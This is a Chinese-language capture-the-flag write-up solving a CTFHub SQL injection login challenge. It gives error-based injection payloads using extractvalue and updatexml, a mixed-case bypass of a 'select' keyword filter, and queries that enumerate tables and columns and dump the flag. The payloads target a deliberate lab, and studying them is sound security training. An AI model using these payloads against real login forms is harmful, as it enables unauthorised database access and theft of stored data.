---
layout: null
---

### 题目名称：SQL注入-2

题目来源：CTFHub（原题：N1Book-第一章Web入门-CTF中的SQL注入-SQL注入-2）

题目类别：Web

题目描述：

页面是一个后台登录框，标题是「登录N1后台管理系统」，前端用 Semantic UI，登录请求由 js/index.js 里的 ajax 发出。

页面源码底部有一句注释：

```html
<!-- 如果觉得太难了，可以在url后加入?tips=1 开启mysql错误提示,使用burp发包就可以看到啦-->
```

### 解题思路

先看 js/index.js，登录是 ajax 发的，POST 到当前页面地址（GetUrlPara 会把 ? 后面的部分切掉），参数名是 name 和 pass，返回 JSON，靠 data.error 判断成功还是失败。所以要手工发包，并且把 tips=1 加在请求的 URL 上。

按注释的提示，POST 到 /login.php?tips=1，再传一个单引号，页面直接吐出了 MySQL 报错原文，说明这里可以用报错注入，闭合方式是单引号。

用 extractvalue 把库名、版本、用户都带出来，接着想查表名，发现子查询报了语法错误，报错停在 from 前面——说明 select 这个关键字被过滤掉了。试了小写、大写、版本注释、注释隔开都不行，最后试 SeLeCt 这种大小写混写居然成功了，说明过滤是区分大小写的。

绕过之后就能正常拖库，表是 fl4g，列是 flag。

### 详细步骤

1. 打开登录页，看 js/index.js，确认是 ajax 提交

    ```javascript
    $.ajax({
        url: URL, type: "POST", dataType: "json",
        data: { name : name, pass: password_ },
        success: function(data) {
            if(data.error == '0'){ window.location.href = 'user.php'; }
            else { $("#msg").html(data.msg) }
        }
    })
    ```

    参数名是 name 和 pass，而且 URL 里的 query 会被 GetUrlPara 切掉，所以要手工发包

2. 按注释提示，POST 到 /login.php?tips=1，先传一个单引号

    ```
    name=1'&pass=1
    ```

    返回：

    ```
    string(152) "You have an error in your SQL syntax; ... near '1''' at line 1"
    ```

    确认是单引号闭合，且报错回显开着

3. 用 extractvalue 报错注入，先拿基础信息

    ```
    1' and extractvalue(1,concat(0x7e,database()))#
    1' and extractvalue(1,concat(0x7e,version()))#
    1' and updatexml(1,concat(0x7e,user()),1)#
    ```

    依次返回 note、10.1.44-MariaDB-0+deb9u1、ctfhub@127.0.0.1

4. 想查表名，发现 select 被过滤

    ```
    1' and extractvalue(1,concat(0x7e,(select table_name from information_schema.tables limit 0,1)))#
    ```

    报错停在 from 前面，说明 select 被吃掉了

5. 试几种绕过

    ```
    select                → 失败（关键字被吃）
    SeLeCt                → 成功
    seselectlect          → 成功
    /*!50000select*/      → 失败
    sel/**/ect            → 失败
    ```

    过滤是区分大小写的，用大小写混写就能过

6. 拖库，拿表名和列名

    ```
    1' and extractvalue(1,concat(0x7e,(SeLeCt group_concat(table_name) from information_schema.tables where table_schema=database())))#
    1' and extractvalue(1,concat(0x7e,(SeLeCt group_concat(column_name) from information_schema.columns where table_schema=database())))#
    ```

    表名是 fl4g、users，列名是 flag、id、username、passwd

    extractvalue 的报错只显示 32 个字符左右，所以用 mid 分段取

7. 读 fl4g 表

    ```
    1' and extractvalue(1,concat(0x7e,(SeLeCt group_concat(flag) from fl4g)))#
    ```

    返回 n1book{login_sqli_is_nice}，获得flag

### Payload

```
name=1' and extractvalue(1,concat(0x7e,(SeLeCt group_concat(flag) from fl4g)))#
```

（请求地址要带上 `?tips=1` 才会有报错回显）

### flag

n1book{login_sqli_is_nice}

### 总结&反思
